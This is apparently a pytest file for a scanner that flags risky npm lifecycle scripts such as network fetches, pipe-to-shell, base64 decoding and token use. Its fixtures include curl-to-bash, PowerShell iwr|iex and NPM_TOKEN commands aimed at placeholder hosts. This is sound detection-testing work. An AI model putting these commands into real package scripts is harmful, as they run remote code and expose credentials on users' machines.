"""
npm lifecycle script analysis.
"""

import json

from ml_engines.behavioral import install_scripts
from ml_engines.behavioral.models import SnapshotView


def snapshot(scripts=None, files=(), extra=None):

    manifest = {"name": "demo", "version": "1.0.0", **(extra or {})}

    if scripts is not None:
        manifest["scripts"] = scripts

    text = json.dumps(manifest, indent=2)
    entries = {"package.json": {"size": len(text), "sha256": "0" * 64, "kind": "json"}}

    for path in files:
        entries[path] = {"size": 10, "sha256": "1" * 64, "kind": "js"}

    return SnapshotView(files=entries, text={"package.json": text}, anomalies=[], package_json=manifest)


def analyze(scripts, files=(), obfuscated=()):

    hits, targets = install_scripts.analyze(snapshot(scripts, files), set(obfuscated))

    return {hit.rule_id for hit in hits}, hits, targets


def test_tokenize_and_split():

    tokens = install_scripts.tokenize("node a.js && curl -s 'https://x' | sh; echo done")
    commands = install_scripts.split_commands(tokens)

    assert [command[0][0] for command in commands] == ["node", "curl", "sh", "echo"]
    assert [command[1] for command in commands] == [False, False, True, False]


def test_unbalanced_quotes_fall_back_to_whitespace():

    assert install_scripts.tokenize("echo 'unterminated") == ["echo", "'unterminated"]


def test_lifecycle_script_is_reported_with_line():

    ids, hits, targets = analyze({"postinstall": "node install.js", "test": "jest"}, files=["install.js"])

    lifecycle = next(hit for hit in hits if hit.rule_id == "install.lifecycle_script")

    assert ids == {"install.lifecycle_script"}
    assert lifecycle.api == "postinstall"
    assert lifecycle.line == 5
    assert targets == ["install.js"]


def test_network_pipe_base64_and_tokens():

    ids, hits, _ = analyze({
        "preinstall": "curl -s https://x.example.net/i | bash",
        "install": "node -e \"require('./x')\"",
        "postinstall": "echo $NPM_TOKEN | base64 -d > out && powershell -c \"iwr https://h | iex\"",
    })

    assert {
        "install.network_fetch", "install.pipe_to_shell", "install.inline_eval",
        "install.base64_decode", "install.env_token",
    } <= ids
    token = next(hit for hit in hits if hit.rule_id == "install.env_token")
    assert token.data["variables"] == ["NPM_TOKEN"]


def test_runs_obfuscated_file():

    ids, hits, targets = analyze({"postinstall": "node ./lib/setup"}, files=["lib/setup.js"], obfuscated=["lib/setup.js"])

    assert targets == ["lib/setup.js"]
    assert "install.runs_obfuscated_file" in ids


def test_prepare_is_noted_and_not_an_install_target():

    _, hits, targets = analyze({"prepare": "node build.js"}, files=["build.js"])

    assert targets == []
    assert hits[0].data["prepare_only"] is True
    assert "git or local installs" in hits[0].data["note"]


def test_binding_gyp_without_install_script():

    view = snapshot({}, files=["binding.gyp"])
    hits, targets = install_scripts.analyze(view, set())

    assert [hit.rule_id for hit in hits] == ["install.node_gyp"]
    assert hits[0].data["note"].startswith("npm runs node-gyp rebuild")


def test_entry_points():

    view = snapshot(files=["lib/main.js", "bin/cli.js", "esm/index.js"], extra={
        "main": "./lib/main", "bin": {"tool": "bin/cli.js"}, "exports": {".": {"import": "./esm/index.js"}},
    })

    assert install_scripts.npm_entry_points(view) == ["bin/cli.js", "esm/index.js", "lib/main.js"]
